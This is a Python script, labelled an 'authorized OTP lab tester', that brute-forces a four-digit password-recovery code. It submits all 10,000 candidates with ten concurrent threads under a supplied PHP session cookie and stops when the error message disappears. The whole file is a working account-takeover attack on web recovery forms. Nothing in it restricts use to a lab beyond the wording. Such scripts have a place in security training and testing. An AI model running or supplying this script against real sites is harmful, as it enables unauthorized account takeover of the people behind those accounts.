import requests
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed


class OTPTester:
    def __init__(self, url, session_cookie, max_workers=10):
        self.url = url
        self.max_workers = max_workers
        self.stop_event = threading.Event()

        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0",
            "Accept": "text/html,application/xhtml+xml",
            "Content-Type": "application/x-www-form-urlencoded",
        })

        self.session.cookies.update({
            "PHPSESSID": session_cookie
        })

    def generate_codes(self, start=0, end=10000):
        """
        Generate zero-padded four-digit values.
        Example: 0000, 0001, 0002...
        """
        for number in range(start, end):
            if self.stop_event.is_set():
                break

            yield f"{number:04d}"

    def test_code(self, code):
        """
        Submit one candidate code to the authorized lab.
        """

        if self.stop_event.is_set():
            return None

        data = {
            "recovery_code": code,
            "s": "106"
        }

        try:
            response = self.session.post(
                self.url,
                data=data,
                timeout=5
            )

            if "Invalid or expired recovery code!" not in response.text:
                self.stop_event.set()

                print(f"\n[+] Possible valid code found: {code}")

                return code

        except requests.RequestException as error:
            print(f"[!] Request error for {code}: {error}")

        return None

    def run(self):
        """
        Run the bounded authorized test.
        """

        print("[*] Starting lab test...")

        with ThreadPoolExecutor(
            max_workers=self.max_workers
        ) as executor:

            futures = {
                executor.submit(self.test_code, code): code
                for code in self.generate_codes()
            }

            for future in as_completed(futures):

                result = future.result()

                if result:
                    print(f"[+] Testing stopped at: {result}")
                    return result

        print("[-] No matching code found.")
        return None


def main():

    print("=== Authorized OTP Lab Tester ===")

    target_url = input("Enter the authorized lab URL: ").strip()

    session_cookie = input(
        "Enter your lab session cookie value: "
    ).strip()

    tester = OTPTester(
        url=target_url,
        session_cookie=session_cookie,
        max_workers=10
    )

    tester.run()


if __name__ == "__main__":
    main()